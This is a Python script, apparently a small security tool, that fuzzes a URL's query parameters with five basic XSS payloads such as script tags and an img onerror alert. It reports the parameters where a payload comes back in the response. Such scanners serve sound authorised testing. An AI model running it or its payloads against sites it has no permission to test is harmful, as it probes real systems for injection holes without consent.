import requests
import sys
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

# List of common XSS payloads
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "'\"><script>alert('XSS')</script>"
]

def scan_xss(url):
    """
    Scans a URL for potential XSS vulnerabilities in query parameters.
    
    Args:
        url (str): The target URL to scan.
    """
    parsed_url = urlparse(url)
    params = parse_qs(parsed_url.query)
    
    if not params:
        print(f"[-] No query parameters found in URL: {url}")
        return

    print(f"[*] Starting XSS scan for: {url}")
    print(f"[*] Found parameters: {', '.join(params.keys())}")
    
    found_vulnerabilities = 0

    for param in params:
        for payload in XSS_PAYLOADS:
            # Create a copy of params and inject payload
            test_params = params.copy()
            test_params[param] = [payload]
            
            # Reconstruct URL
            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse(parsed_url._replace(query=new_query))
            
            try:
                response = requests.get(test_url, timeout=5)
                # Check if payload is reflected in the response body
                if payload in response.text:
                    print(f"[!] Potential XSS found!")
                    print(f"    Parameter: {param}")
                    print(f"    Payload: {payload}")
                    print(f"    URL: {test_url}")
                    found_vulnerabilities += 1
                    break # Move to next parameter
            except requests.RequestException as e:
                print(f"[!] Error requesting {test_url}: {e}")

    if found_vulnerabilities == 0:
        print("[+] No XSS reflections detected in query parameters.")
    else:
        print(f"[!] Total potential XSS vulnerabilities detected: {found_vulnerabilities}")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python security_tools/xss_fuzzer.py <url_with_params>")
        print("Example: python security_tools/xss_fuzzer.py 'http://example.com/search?q=test'")
        sys.exit(1)
        
    target_url = sys.argv[1]
    scan_xss(target_url)
